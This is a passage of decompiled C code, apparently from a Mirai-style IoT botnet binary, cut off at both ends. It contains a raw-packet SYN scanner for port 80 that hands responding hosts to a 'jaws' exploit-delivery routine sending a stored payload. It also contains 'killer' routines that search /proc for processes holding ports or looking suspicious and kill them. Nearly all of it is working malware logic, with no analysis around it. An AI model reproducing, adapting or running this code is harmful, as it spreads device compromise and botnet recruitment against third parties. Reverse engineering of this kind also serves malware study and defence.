                 uVar13 | (uVar18 << 0x10) >> 8 | (uVar10 >> 0x10 & 0xff) << 0x10 |
                 uVar10 & 0xff000000;
            pbVar3[10] = 0;
            pbVar3[0xb] = 0;
            uVar4 = checksum_generic(pbVar3,0x14);
            pbVar3 = DAT_00011d4c;
            *(undefined4 *)(pbVar2 + 0x18) = *(undefined4 *)(DAT_00011d4c + 0x10);
            *(undefined2 *)(pbVar3 + 10) = uVar4;
            pbVar2[0x16] = 0;
            pbVar2[0x17] = 0x50;
            pbVar2[0x24] = 0;
            pbVar2[0x25] = 0;
            uVar4 = checksum_tcpudp(pbVar3,pbVar3 + 0x14,0x1400,0x14);
            pbVar3 = DAT_00011d4c;
            iVar17 = *DAT_00011d48;
            local_4c.sa_data._2_4_ = *(undefined4 *)(DAT_00011d4c + 0x10);
            *(undefined2 *)(pbVar2 + 0x24) = uVar4;
            local_4c.sa_data._0_2_ = *(undefined2 *)(pbVar2 + 0x16);
            local_4c.sa_family = 2;
            sendto(iVar17,pbVar3,0x28,0x4000,&local_4c,0x10);
            local_2c[0] = local_2c[0] + 1;
            unaff_r9 = iVar6;
          } while (local_2c[0] < 0x140);
        }
        piVar11 = __GI___errno_location();
        iVar6 = 0;
        while( true ) {
          do {
            *piVar11 = 0;
            uVar10 = recvfrom(*DAT_00011d48,auStack_736,0x5ea,0x4000,(sockaddr *)0x0,
                              (socklen_t *)0x0);
            if (((int)uVar10 < 1) || (*piVar11 == 0xb)) goto LAB_000118f8;
          } while ((((uVar10 < 0x28) ||
                    (((local_726 != *DAT_00011d3c || (local_72d != '\x06')) || (local_722 != 0x5000)
                     ))) || (((((uint)local_720 != (uVar9 & 0xffff) || ((local_715 & 2) == 0)) ||
                              ((local_715 & 0x10) == 0)) ||
                             (((local_715 & 4) != 0 || ((local_715 & 1) != 0)))))) ||
                  (uVar10 = (local_71a >> 0x18 | (local_71a & 0xff0000) >> 8 |
                             (local_71a & 0xff00) << 8 | local_71a << 0x18) - 1,
                  (uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 |
                  uVar10 * 0x1000000) != local_72a));
          if (0xff < iVar6) break;
          iVar17 = iVar6 * 0x518 + *DAT_00011d44;
          if (*(int *)(iVar17 + 8) != 0) {
            iVar15 = (iVar6 + 1) * 0x518 + *DAT_00011d44;
            do {
              iVar17 = iVar15;
              iVar6 = iVar6 + 1;
              if (iVar6 == 0x100) goto LAB_000118f8;
              iVar15 = iVar17 + 0x518;
            } while (*(int *)(iVar17 + 8) != 0);
          }
          if (iVar17 == 0) break;
          *(uint *)(iVar17 + 0xc) = local_72a;
          *(undefined2 *)(iVar17 + 0x10) = 0x5000;
          jaws_setup_connection();
        }
LAB_000118f8:
        local_cc.fds_bits[0] = 0;
        iVar6 = 4;
        do {
          iVar17 = iVar6 + 4;
          *(undefined4 *)((int)local_cc.fds_bits + iVar6) = 0;
          iVar6 = iVar17;
        } while (iVar17 != 0x80);
        local_14c.fds_bits[0] = 0;
        iVar6 = 4;
        do {
          iVar17 = iVar6 + 4;
          *(undefined4 *)((int)local_14c.fds_bits + iVar6) = 0;
          iVar6 = iVar17;
        } while (iVar17 != 0x80);
        uVar13 = 0;
        uVar10 = 0;
        local_2c[0] = 0;
        do {
          iVar15 = *DAT_00011d44;
          iVar6 = local_2c[0] * 0x518;
          iVar17 = iVar6 + iVar15;
          if (*(int *)(iVar17 + 8) != 0) {
            if ((uint)(*DAT_00011d40 - *(int *)(iVar17 + 4)) < 6) {
              if (*(int *)(iVar17 + 8) - 1U < 3) {
                uVar18 = *(uint *)(iVar6 + iVar15);
                local_14c.fds_bits[uVar18 >> 5] =
                     local_14c.fds_bits[uVar18 >> 5] | 1 << (uVar18 & 0x1f);
                if ((int)uVar10 < (int)uVar18) {
                  uVar10 = uVar18;
                }
              }
              else {
                uVar18 = *(uint *)(iVar6 + iVar15);
                if ((int)uVar13 < (int)uVar18) {
                  uVar13 = uVar18;
                }
                local_cc.fds_bits[uVar18 >> 5] =
                     local_cc.fds_bits[uVar18 >> 5] | 1 << (uVar18 & 0x1f);
              }
            }
            else {
              close(*(int *)(iVar6 + iVar15));
              *(undefined4 *)(iVar6 + iVar15) = 0xffffffff;
              *(undefined4 *)(iVar17 + 8) = 0;
              util_zero(iVar17 + 0x18,0x100);
            }
          }
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < 0x100);
        local_3c.tv_sec = 1;
        if ((int)uVar10 < (int)uVar13) {
          uVar10 = uVar13;
        }
        local_3c.tv_usec = 0;
        select(uVar10 + 1,&local_cc,&local_14c,(fd_set *)0x0,&local_3c);
        tVar7 = time((time_t *)0x0);
        local_2c[0] = 0;
        *DAT_00011d40 = tVar7;
        do {
          iVar17 = *DAT_00011d44;
          iVar6 = local_2c[0] * 0x518;
          uVar10 = *(uint *)(iVar6 + iVar17);
          piVar16 = (int *)(iVar6 + iVar17);
          if (uVar10 != 0xffffffff) {
            iVar15 = (uVar10 >> 5) * 4;
            uVar13 = uVar10 & 0x1f;
            if ((local_14c.fds_bits[uVar10 >> 5] >> uVar13 & 1U) == 0) {
LAB_00011aac:
              if ((*(int *)((int)local_cc.fds_bits + iVar15) >> uVar13 & 1U) != 0) {
                while (piVar16[2] != 0) {
                  if (piVar16[5] == 0x100) {
                    memmove(piVar16 + 6,piVar16 + 0x16,0xc0);
                    piVar16[5] = piVar16[5] + -0x40;
                  }
                  piVar14 = piVar16 + 6;
                  *piVar11 = 0;
                  pvVar8 = (void *)((int)piVar14 + piVar16[5]);
                  sVar12 = recv(*piVar16,pvVar8,0x100 - piVar16[5],0x4000);
                  if (sVar12 < 1) {
                    if (sVar12 == 0) {
                      *piVar11 = 0x68;
                    }
                    else {
                      if (sVar12 != -1) goto LAB_00011c40;
                      if (*piVar11 == 0xb) break;
                    }
                    if (piVar16[2] != 2) {
                      close(*piVar16);
                      piVar16[2] = 0;
                      *piVar16 = -1;
                      util_zero(piVar14,0x100);
                      break;
                    }
                    close(*piVar16);
                    jaws_setup_connection(piVar16);
                  }
                  else {
                    iVar6 = 0;
                    do {
                      if (*(char *)(iVar6 + (int)pvVar8) == '\0') {
                        *(undefined1 *)(iVar6 + (int)pvVar8) = 0x41;
                      }
                      iVar6 = iVar6 + 1;
                    } while (iVar6 != sVar12);
LAB_00011c40:
                    tVar7 = *DAT_00011d40;
                    piVar16[5] = piVar16[5] + sVar12;
                    piVar16[1] = tVar7;
                    iVar6 = util_strlen(piVar14);
                    *(undefined1 *)((int)piVar16 + iVar6 + 0x18) = 0;
                  }
                }
              }
            }
            else {
              local_34 = 4;
              local_30 = 0;
              iVar15 = getsockopt(uVar10,1,4,&local_30,&local_34);
              if (iVar15 == 0 && local_30 == 0) {
                if (piVar16[2] == 2) {
                  piVar14 = piVar16 + 0x46;
                  util_strcpy(piVar14,DAT_00011d50);
                  iVar15 = *(int *)(iVar6 + iVar17);
                  __n = util_strlen(piVar14);
                  send(iVar15,piVar14,__n,0x4000);
                  util_zero(piVar14,0x400);
                  util_zero(piVar16 + 6,0x100);
                  close(*(int *)(iVar6 + iVar17));
                  jaws_setup_connection(piVar16);
                  piVar16[2] = 3;
                  goto LAB_00011ac4;
                }
                if (piVar16[2] != 3) {
                  uVar13 = *(uint *)(iVar6 + iVar17) & 0x1f;
                  iVar15 = (*(uint *)(iVar6 + iVar17) >> 5) << 2;
                  piVar16[2] = 2;
                  goto LAB_00011aac;
                }
              }
              close(*(int *)(iVar6 + iVar17));
              *(undefined4 *)(iVar6 + iVar17) = 0xffffffff;
              piVar16[2] = 0;
            }
          }
LAB_00011ac4:
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < 0x100);
      } while( true );
    }
    close(*DAT_00011d48);
  }
  exit(0);
}

// ---- killer_kill @ 00011d54 ----

void killer_kill(void)

{
  if (0 < *DAT_00011d7c) {
    kill(*DAT_00011d7c,9);
  }
  return;
}

// ---- find_inode_for_port @ 00011d80 ----
char find_inode_for_port(uint param_1,int param_2,char *param_3,int param_4)

{
  char cVar1;
  int iVar2;
  FILE *__stream;
  char *pcVar3;
  undefined4 uVar4;
  char *pcVar5;
  char *pcVar6;
  char cVar7;
  undefined4 *puVar8;
  int iVar9;
  char local_260;
  char local_25f [511];
  char *local_60 [9];
  undefined4 local_3c;
  undefined1 local_30;
  undefined1 local_2f;
  undefined1 local_2e;
  undefined1 local_2d;
  undefined1 local_2c;
  
  *param_3 = '\0';
  util_itoa(param_1 >> 8 | (param_1 & 0xff) << 8,0x10,&local_30);
  iVar2 = util_strlen(&local_30);
  if (iVar2 == 2) {
    local_2d = local_2f;
    local_2e = local_30;
    local_30 = 0x30;
    local_2f = 0x30;
    local_2c = 0;
  }
  puVar8 = (undefined4 *)(param_2 * 8 + DAT_00011fdc);
  iVar2 = 0;
  do {
    cVar1 = *param_3;
    if (cVar1 != '\0') goto LAB_00011fc0;
    __stream = fopen((char *)*puVar8,DAT_00011fe0);
    if (__stream != (FILE *)0x0) {
      pcVar3 = fgets(&local_260,0x200,__stream);
      if (pcVar3 != (char *)0x0) {
        do {
          do {
            do {
              pcVar3 = fgets(&local_260,0x200,__stream);
              if (pcVar3 == (char *)0x0) goto LAB_00011fa4;
              iVar9 = 0;
              cVar1 = local_260;
              pcVar3 = &local_260;
              cVar7 = local_260;
              if (local_260 != '\0') {
                cVar7 = '\x01';
              }
              while (cVar7 != '\0') {
                while (cVar1 == '\t' || cVar1 == ' ') {
                  pcVar3 = pcVar3 + 1;
                  cVar1 = *pcVar3;
                }
                if (cVar1 == '\0') break;
                pcVar6 = pcVar3;
                if (((cVar1 != ' ') && (cVar1 != '\t')) && (pcVar5 = pcVar3, cVar1 != '\n')) {
                  while( true ) {
                    pcVar5 = pcVar5 + 1;
                    cVar1 = *pcVar5;
                    cVar7 = cVar1;
                    if (cVar1 != '\0') {
                      cVar7 = '\x01';
                    }
                    pcVar6 = pcVar5;
                    if (cVar1 == ' ' || cVar1 == '\0') break;
                    if ((cVar1 == '\t') || (cVar1 == '\n')) goto LAB_00011ed8;
                  }
                  if (cVar7 == '\0') goto LAB_00011ee0;
                }
LAB_00011ed8:
                pcVar5 = pcVar6 + 1;
                *pcVar6 = '\0';
LAB_00011ee0:
                local_60[iVar9] = pcVar3;
                cVar1 = *pcVar5;
                iVar9 = iVar9 + 1;
                cVar7 = cVar1;
                if (cVar1 != '\0') {
                  cVar7 = '\x01';
                }
                pcVar3 = pcVar5;
                if (0xb < iVar9) {
                  cVar7 = '\0';
                }
              }
            } while (iVar9 < 10);
            uVar4 = DAT_00011fe8;
            if (param_2 == 0) {
              uVar4 = DAT_00011fe4;
            }
            iVar9 = util_strcmp(local_60[3],uVar4);
          } while (iVar9 != 0);
          cVar1 = *local_60[1];
          pcVar3 = local_60[1];
          pcVar6 = local_60[1];
          while (cVar1 != '\0') {
            if (cVar1 == ':') {
              pcVar6 = pcVar3;
            }
            pcVar3 = pcVar3 + 1;
            cVar1 = *pcVar3;
          }
          uVar4 = util_strlen(pcVar6 + 1);
          iVar9 = util_stristr(pcVar6 + 1,uVar4,&local_30);
          uVar4 = local_3c;
        } while ((iVar9 != 0) || (iVar9 = util_strlen(local_3c), param_4 + -1 < iVar9));
        util_strcpy(param_3,uVar4);
      }
LAB_00011fa4:
      fclose(__stream);
    }
    iVar2 = iVar2 + 1;
    puVar8 = puVar8 + 1;
  } while (iVar2 != 2);
  cVar1 = *param_3;
LAB_00011fc0:
  if (cVar1 != '\0') {
    cVar1 = '\x01';
  }
  return cVar1;
}

// ---- reclaim @ 00011fec ----

int reclaim(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  DIR *__dirp;
  dirent *pdVar2;
  long lVar3;
  __pid_t _Var4;
  DIR *__dirp_00;
  ssize_t sVar5;
  char *pcVar6;
  uint uVar7;
  int local_205c;
  char acStack_2058 [4096];
  char acStack_1058 [4096];
  char acStack_58 [32];
  char acStack_38 [20];
  
  local_205c = 0;
  while( true ) {
    iVar1 = find_inode_for_port(param_1,param_2,acStack_38,0x10);
    if ((iVar1 == 0) || (__dirp = opendir(DAT_000121e8), __dirp == (DIR *)0x0)) {
      return 1;
    }
    iVar1 = -1;
    while ((pdVar2 = readdir(__dirp), pdVar2 != (dirent *)0x0 && (iVar1 == -1))) {
      if ((byte)pdVar2->d_name[0] - 0x30 < 10) {
        lVar3 = strtol(pdVar2->d_name,(char **)0x0,10);
        if ((lVar3 != *DAT_000121ec) && (_Var4 = getppid(), lVar3 != _Var4)) {
          snprintf(acStack_58,0x20,DAT_000121f0,pdVar2->d_name);
          snprintf(acStack_1058,0x1000,DAT_000121f4,acStack_58);
          __dirp_00 = opendir(acStack_1058);
          if (__dirp_00 != (DIR *)0x0) {
            while( true ) {
              pdVar2 = readdir(__dirp_00);
              if ((pdVar2 == (dirent *)0x0) || (iVar1 != -1)) break;
              if (pdVar2->d_name[0] != '.') {
                snprintf(acStack_1058,0x1000,DAT_000121f8,acStack_58,pdVar2->d_name);
                sVar5 = readlink(acStack_1058,acStack_2058,0xfff);
                if (0 < sVar5) {
                  acStack_2058[sVar5] = '\0';
                  pcVar6 = strstr(acStack_2058,acStack_38);
                  if (pcVar6 != (char *)0x0) {
                    iVar1 = lVar3;
                  }
                }
              }
            }
            closedir(__dirp_00);
          }
        }
      }
    }
    closedir(__dirp);
    if (iVar1 < 1) break;
    kill(iVar1,9);
    local_205c = local_205c + 1;
    sleep(2);
    if (local_205c == 5) {
      uVar7 = find_inode_for_port(param_1,param_2,acStack_38,0x10);
      iVar1 = 1 - uVar7;
      if (1 < uVar7) {
        iVar1 = 0;
      }
      return iVar1;
    }
  }
  return 1;
}

// ---- killer_kill_by_port @ 000121fc ----

undefined1 killer_kill_by_port(undefined4 param_1)

{
  undefined1 uVar1;
  
  uVar1 = reclaim(param_1,0);
  return uVar1;
}

// ---- inspect_pid @ 0001221c ----
undefined4 inspect_pid(int param_1,undefined4 param_2,int param_3,int param_4)

{
  bool bVar1;
  char cVar2;
  ushort uVar3;
  int iVar4;
  byte bVar5;
  ssize_t sVar6;
  size_t sVar7;
  char *pcVar8;
  int *piVar9;
  char *pcVar10;
  int iVar11;
  FILE *__stream;
  DIR *__dirp;
  dirent *pdVar12;
  time_t tVar13;
  int iVar14;
  int *piVar15;
  uint uVar16;
  int *piVar17;
  int iVar18;
  uint uVar19;
  long lVar20;
  char *pcVar21;
  uint uVar22;
  long lVar23;
  int iVar24;
  bool bVar25;
  bool bVar26;
  long local_40f8;
  char local_40f0 [4096];
  char acStack_30f0 [4096];
  char acStack_20f0 [4096];
  char acStack_10f0 [2048];
  char acStack_8f0 [1024];
  byte local_4f0 [512];
  char acStack_2f0 [256];
  char acStack_1f0 [128];
  stat sStack_170;
  stat sStack_118;
  char acStack_c0 [63];
  char acStack_81 [65];
  int iStack_40;
  int iStack_3c;
  char local_34 [8];
  undefined4 local_2c [2];
  
  pcVar10 = acStack_81 + 1;
  memset(acStack_20f0,0,0x1000);
  memset(local_4f0,0,0x200);
  memset(pcVar10,0,0x40);
  memset(acStack_30f0,0,0x1000);
  if (param_1 == *DAT_00013244) {
    return 0;
  }
  if (0 < *DAT_00013248) {
    iVar14 = 0;
    piVar15 = DAT_0001324c;
    do {
      iVar14 = iVar14 + 1;
      if (((param_1 == *piVar15) && (piVar15[2] == param_3)) && (piVar15[3] == param_4)) {
        return 0;
      }
      piVar15 = piVar15 + 4;
    } while (iVar14 != *DAT_00013248);
  }
  if (0 < *DAT_00013250) {
    if (param_1 == *DAT_00013254) {
      return 0;
    }
    iVar14 = 0;
    while (iVar14 = iVar14 + 1, iVar14 != *DAT_00013250) {
      if (param_1 == DAT_00013254[iVar14 * 4]) {
        return 0;
      }
    }
  }
  snprintf(acStack_c0,0x40,DAT_00013258,param_1);
  sVar6 = readlink(acStack_c0,acStack_20f0,0xfff);
  bVar1 = 0 < sVar6;
  if (bVar1) {
    acStack_20f0[sVar6] = '\0';
  }
  snprintf(acStack_c0,0x40,DAT_0001325c,param_1);
  iVar14 = open(acStack_c0,0);
  if (iVar14 != -1) {
    sVar6 = read(iVar14,local_4f0,0x1ff);
    close(iVar14);
    if (-1 < sVar6) {
      iVar14 = 0;
      local_4f0[sVar6] = 0;
      bVar5 = local_4f0[0];
      if (sVar6 != 0) {
        while (bVar5 != 0) {
          iVar14 = iVar14 + 1;
          bVar5 = local_4f0[iVar14];
        }
      }
    }
  }
  snprintf(acStack_c0,0x40,DAT_00013260,param_1);
  iVar14 = open(acStack_c0,0);
  if (iVar14 != -1) {
    sVar6 = read(iVar14,pcVar10,0x3f);
    close(iVar14);
    if (((-1 < sVar6) && (pcVar10[sVar6] = '\0', sVar6 != 0)) &&
       ((sVar7 = strlen(pcVar10), sVar7 != 0 && (acStack_81[sVar7] == '\n')))) {
      acStack_81[sVar7] = '\0';
    }
  }
  snprintf(acStack_c0,0x40,DAT_00013264,param_1);
  iVar14 = stat(acStack_c0,&sStack_118);
  if (iVar14 != 0) {
    return 0;
  }
  pcVar8 = DAT_00013268;
  piVar15 = DAT_0001326c;
  if ((!bVar1) ||
     (sVar6 = readlink(DAT_00013278,acStack_30f0,0xfff), pcVar8 = DAT_00013268,
     piVar15 = DAT_0001326c, sVar6 < 1)) {
LAB_000124d8:
    pcVar8 = strstr(pcVar10,pcVar8);
    pcVar21 = DAT_00013270;
    if (pcVar8 == (char *)0x0) goto LAB_000124cc;
    pcVar10 = DAT_00013270;
    piVar15 = DAT_00013274;
    if (!bVar1) {
      return 1;
    }
    while( true ) {
      sVar7 = strlen(pcVar10);
      iVar14 = strncmp(acStack_20f0,pcVar10,sVar7);
      piVar17 = DAT_00013274;
      if (iVar14 == 0) break;
      pcVar10 = (char *)piVar15[1];
      piVar15 = piVar15 + 1;
      if (pcVar10 == (char *)0x0) {
        return 1;
      }
    }
    goto LAB_00012544;
  }
  acStack_30f0[sVar6] = '\0';
  pcVar8 = strstr(acStack_30f0,DAT_0001327c);
  if (pcVar8 != (char *)0x0) {
    *pcVar8 = '\0';
  }
  iVar14 = strcmp(acStack_30f0,acStack_20f0);
  piVar17 = DAT_00013254;
  pcVar8 = DAT_00013268;
  piVar15 = DAT_0001326c;
  if (iVar14 != 0) goto LAB_000124d8;
  iVar14 = *DAT_00013250;
  if (0x1ff < iVar14) {
    memmove(DAT_00013254,DAT_00013254 + 4,0x1ff0);
    piVar17[0x7fc] = param_1;
    piVar17[0x7fe] = 0;
    piVar17[0x7ff] = 0;
    return 0;
  }
  piVar15 = (int *)(iVar14 * 0x10);
  iVar14 = iVar14 + 1;
  piVar9 = (int *)((int)piVar15 + (int)DAT_00013254);
  goto LAB_00012588;
LAB_000124cc:
  pcVar8 = (char *)piVar15[1];
  piVar15 = piVar15 + 1;
  if (pcVar8 == (char *)0x0) goto LAB_00012650;
  goto LAB_000124d8;
LAB_00012650:
  piVar17 = DAT_00013274;
  if (bVar1) {
LAB_00012544:
    do {
      sVar7 = strlen(pcVar21);
      iVar14 = strncmp(acStack_20f0,pcVar21,sVar7);
      if (iVar14 == 0) {
        iVar24 = *DAT_00013250;
        if (0x1ff < iVar24) goto LAB_00012ab8;
        iVar14 = iVar24 + 1;
        piVar9 = (int *)(iVar24 * 0x10 + (int)DAT_00013254);
        piVar15 = DAT_00013254;
        piVar17 = (int *)(iVar24 * 0x10);
        goto LAB_00012588;
      }
      pcVar21 = (char *)piVar17[1];
      piVar17 = piVar17 + 1;
    } while (pcVar21 != (char *)0x0);
    uVar22 = 0;
  }
  else {
    uVar22 = 1;
  }
  pcVar10 = strstr(acStack_20f0,DAT_00013280);
  if ((pcVar10 != (char *)0x0) && (uVar22 = uVar22 + 1, 2 < uVar22)) {
    return 1;
  }
  pcVar10 = strstr(acStack_20f0,DAT_00013284);
  if (((((pcVar10 != (char *)0x0) ||
        (pcVar10 = strstr(acStack_20f0,DAT_00013288), pcVar10 != (char *)0x0)) ||
       (pcVar10 = strstr(acStack_20f0,DAT_0001328c), pcVar10 != (char *)0x0)) ||
      (pcVar10 = strstr(acStack_20f0,DAT_00013290), pcVar10 != (char *)0x0)) &&
     (uVar22 = uVar22 + 1, 2 < uVar22)) {
    return 1;
  }
  pcVar10 = strstr(acStack_20f0,DAT_00013294);
  if ((pcVar10 != (char *)0x0) && (uVar22 = uVar22 + 1, 2 < uVar22)) {
    return 1;
  }
  iVar14 = stat(acStack_20f0,&sStack_170);
  if (((iVar14 == 0) && ((sStack_170.st_mode & 2) != 0)) && (uVar22 = uVar22 + 1, 2 < uVar22)) {
    return 1;
  }
  iVar14 = lstat(acStack_20f0,&sStack_170);
  if ((iVar14 == 0) && ((sStack_170.st_mode & 0xf000) == 0xa000)) {
    sVar6 = readlink(acStack_20f0,local_40f0,0xfff);
    if (0 < sVar6) {
      local_40f0[sVar6] = '\0';
      pcVar10 = strstr(local_40f0,DAT_00013284);
      if (((((pcVar10 != (char *)0x0) ||
            (pcVar10 = strstr(local_40f0,DAT_00013288), pcVar10 != (char *)0x0)) ||
           (pcVar10 = strstr(local_40f0,DAT_0001328c), pcVar10 != (char *)0x0)) ||
          (pcVar10 = strstr(local_40f0,DAT_00013290), pcVar10 != (char *)0x0)) &&
         (uVar22 = uVar22 + 1, 2 < uVar22)) {
        return 1;
      }
    }
  }
  pcVar10 = strstr((char *)local_4f0,DAT_00013298);
  if ((((pcVar10 != (char *)0x0) ||
       (pcVar10 = strstr((char *)local_4f0,DAT_000132bc), pcVar10 != (char *)0x0)) ||
      (pcVar10 = strstr((char *)local_4f0,DAT_000132c0), pcVar10 != (char *)0x0)) &&
     (((pcVar10 = strstr(acStack_20f0,DAT_00013298), pcVar10 == (char *)0x0 &&
       (pcVar10 = strstr(acStack_20f0,DAT_000132c0), pcVar10 == (char *)0x0)) &&
      (uVar22 = uVar22 + 1, 2 < uVar22)))) {
    return 1;
  }
  sVar7 = strlen((char *)local_4f0);
  if (((1 < sVar7) && (uVar16 = (uint)local_4f0[0], uVar16 != 0)) &&
     (uVar16 != 0x2f && uVar16 != 0x20)) {
    iVar18 = 0;
    iVar24 = iVar18;
    iVar14 = iVar18;
    do {
      iVar11 = iVar24;
      uVar3 = *(ushort *)(uVar16 * 2 + *DAT_000132a0);
      iVar24 = iVar11 + 1;
      if ((uVar3 & 8) == 0) {
        if ((((uVar3 & 4) != 0) &&
            (cVar2 = *(char *)(uVar16 * 2 + *DAT_0001329c), cVar2 != 'a' && cVar2 != 'e')) &&
           ((cVar2 != 'i' && cVar2 != 'o' && (cVar2 != 'u')))) {
          iVar18 = iVar18 + 1;
        }
      }
      else {
        iVar14 = iVar14 + 1;
      }
      uVar16 = (uint)local_4f0[iVar24];
      uVar19 = uVar16;
      if (uVar16 != 0) {
        uVar19 = 1;
      }
      if (0xf < iVar24) {
        uVar19 = 0;
      }
    } while ((uVar19 != 0) && (uVar16 != 0x2f && uVar16 != 0x20));
    bVar26 = SBORROW4(iVar24,5);
    bVar25 = iVar24 == 5;
    iVar4 = iVar11;
    if (5 < iVar24) {
      bVar26 = SBORROW4(iVar18,4);
      bVar25 = iVar18 == 4;
      iVar4 = iVar18;
    }
    if (((!bVar25 && iVar4 + -4 < 0 == bVar26) || ((3 < iVar24 && (iVar11 <= iVar14)))) &&
       (uVar22 = uVar22 + 1, 2 < uVar22)) {
      return 1;
    }
  }
  pcVar10 = strstr(acStack_20f0,DAT_000132a4);
  if ((((pcVar10 != (char *)0x0) ||
       (pcVar10 = strstr(acStack_20f0,DAT_000132e0), pcVar10 != (char *)0x0)) ||
      (pcVar10 = strstr(acStack_20f0,DAT_000132e4), pcVar10 != (char *)0x0)) &&
     ((((pcVar10 = strstr((char *)local_4f0,DAT_00013284), pcVar10 != (char *)0x0 ||
        (pcVar10 = strstr((char *)local_4f0,DAT_00013288), pcVar10 != (char *)0x0)) ||
       ((pcVar10 = strstr((char *)local_4f0,DAT_0001328c), pcVar10 != (char *)0x0 ||
        (pcVar10 = strstr((char *)local_4f0,DAT_00013290), pcVar10 != (char *)0x0)))) &&
      (uVar22 = uVar22 + 1, 2 < uVar22)))) {
    return 1;
  }
  local_2c[0] = 0;
  snprintf(acStack_c0,0x40,DAT_000132a8,param_1);
  iVar14 = open(acStack_c0,0);
  if (iVar14 == -1) {
LAB_000129c4:
    iVar14 = 0;
  }
  else {
    pcVar10 = acStack_10f0;
    sVar6 = read(iVar14,pcVar10,0x7ff);
    close(iVar14);
    if ((sVar6 < 0) || (pcVar10[sVar6] = '\0', sVar6 == 0)) goto LAB_000129c4;
    if (acStack_10f0[0] == '\0') {
      iVar14 = 0;
    }
    else {
      iVar14 = 0;
      do {
        pcVar21 = strchr(pcVar10,10);
        pcVar8 = DAT_000132ac;
        if (pcVar21 != (char *)0x0) {
          *pcVar21 = '\0';
        }
        iVar24 = strncmp(pcVar10,pcVar8,10);
        if (iVar24 == 0) {
          iVar14 = atoi(pcVar10 + 10);
        }
        else {
          sscanf(pcVar10,DAT_000132b0,local_2c);
        }
        pcVar10 = pcVar21 + 1;
      } while ((pcVar21 != (char *)0x0) && (pcVar21[1] != '\0'));
      if (iVar14 != 0) {
        iVar14 = 1;
      }
    }
  }
  iVar14 = iVar14 + uVar22;
  if (2 < iVar14) {
    return 1;
  }
  snprintf(acStack_c0,0x40,DAT_000132b4,param_1);
  iVar24 = open(acStack_c0,0);
  if (iVar24 == -1) {
LAB_00012b44:
    local_40f8 = 0;
  }
  else {
    sVar6 = read(iVar24,acStack_8f0,0x3ff);
    close(iVar24);
    if (sVar6 < 0) goto LAB_00012b44;
    lVar23 = 0;
    acStack_8f0[sVar6] = '\0';
    if (((sVar6 == 0) || (pcVar10 = rindex(acStack_8f0,0x29), pcVar10 == (char *)0x0)) ||
       (pcVar10 = strtok(pcVar10 + 1,DAT_000132b8), pcVar10 == (char *)0x0)) goto LAB_00012b44;
    lVar20 = 0;
    iVar24 = 1;
    local_40f8 = 0;
    do {
      if (iVar24 == 2) {
        local_40f8 = strtol(pcVar10,(char **)0x0,10);
      }
      else if (iVar24 == 0xc) {
        lVar20 = strtol(pcVar10,(char **)0x0,10);
      }
      else if (iVar24 == 0xd) {
        lVar23 = strtol(pcVar10,(char **)0x0,10);
      }
      pcVar10 = strtok((char *)0x0,DAT_000132b8);
      iVar24 = iVar24 + 1;
    } while (pcVar10 != (char *)0x0);
    if ((200000 < lVar20 + lVar23) && (iVar14 = iVar14 + 1, iVar14 == 3)) {
      return 1;
    }
  }
  if (bVar1) {
    local_34[0] = '\0';
    local_34[1] = '\0';
    local_34[2] = '\0';
    local_34[3] = '\0';
    local_34[4] = '\0';
    local_34[5] = '\0';
    local_34[6] = '\0';
    local_34[7] = '\0';
    iVar24 = open(acStack_20f0,0);
    if (iVar24 != -1) {
      sVar6 = read(iVar24,local_34,7);
      if (sVar6 < 4) {
        close(iVar24);
      }
      else {
        close(iVar24);
        pcVar10 = strstr(local_34,DAT_000132f8);
        if ((pcVar10 != (char *)0x0) && (iVar14 = iVar14 + 1, iVar14 == 3)) {
          return 1;
        }
      }
    }
  }
  if (*DAT_000132c4 != 0) {
    snprintf(acStack_c0,0x40,DAT_000132e8,param_1);
    __dirp = opendir(acStack_c0);
    if (__dirp != (DIR *)0x0) {
      while (pdVar12 = readdir(__dirp), pdVar12 != (dirent *)0x0) {
        if (pdVar12->d_name[0] != '.') {
          snprintf(local_40f0,0x1000,DAT_000132ec,acStack_c0,pdVar12->d_name);
          sVar6 = readlink(local_40f0,acStack_1f0,0x7f);
          if (0 < sVar6) {
            acStack_1f0[sVar6] = '\0';
            iVar24 = sscanf(acStack_1f0,DAT_000132f0,&iStack_40);
            if ((iVar24 == 1) && (0 < *DAT_000132c4)) {
              if ((*DAT_000132f4 == iStack_40) && (DAT_000132f4[1] == iStack_3c)) {
LAB_00012ed4:
                iVar14 = iVar14 + 1;
                closedir(__dirp);
                if (iVar14 == 3) {
                  return 1;
                }
                goto LAB_00012b68;
              }
              iVar24 = 0;
              while (iVar24 = iVar24 + 1, iVar24 != *DAT_000132c4) {
                if ((DAT_000132f4[iVar24 * 2] == iStack_40) &&
                   (DAT_000132f4[iVar24 * 2 + 1] == iStack_3c)) goto LAB_00012ed4;
              }
            }
          }
        }
      }
      closedir(__dirp);
    }
  }
LAB_00012b68:
  iVar24 = stat(DAT_000132c8,&sStack_170);
  if ((((iVar24 == 0) && (bVar1)) &&
      ((pcVar10 = strstr(acStack_20f0,DAT_00013284), pcVar10 != (char *)0x0 ||
       ((((pcVar10 = strstr(acStack_20f0,DAT_00013288), pcVar10 != (char *)0x0 ||
          (pcVar10 = strstr(acStack_20f0,DAT_0001328c), pcVar10 != (char *)0x0)) ||
         (pcVar10 = strstr(acStack_20f0,DAT_00013290), pcVar10 != (char *)0x0)) ||
        (pcVar10 = strstr(acStack_20f0,DAT_00013280), pcVar10 != (char *)0x0)))))) &&
     (iVar14 = iVar14 + 1, iVar14 == 3)) {
    return 1;
  }
  snprintf(acStack_c0,0x40,DAT_000132cc,param_1);
  iVar24 = open(acStack_c0,0);
  if (iVar24 != -1) {
    uVar22 = read(iVar24,local_40f0,0xfff);
    close(iVar24);
    if (((-1 < (int)uVar22) && (local_40f0[uVar22] = '\0', uVar22 != 0)) && (10 < uVar22)) {
      iVar24 = 0;
      do {
        pcVar10 = local_40f0 + iVar24;
        if ((local_40f0[iVar24] == 'L') && (iVar18 = memcmp(pcVar10,DAT_000132d0,0xb), iVar18 == 0))
        {
          if ((pcVar10 != (char *)0x0) && (iVar14 = iVar14 + 1, iVar14 == 3)) {
            return 1;
          }
          break;
        }
        uVar16 = iVar24 + 0xc;
        iVar24 = iVar24 + 1;
      } while (uVar16 <= uVar22);
    }
  }
  if ((((local_40f8 == 1) && (local_4f0[0] != 0)) &&
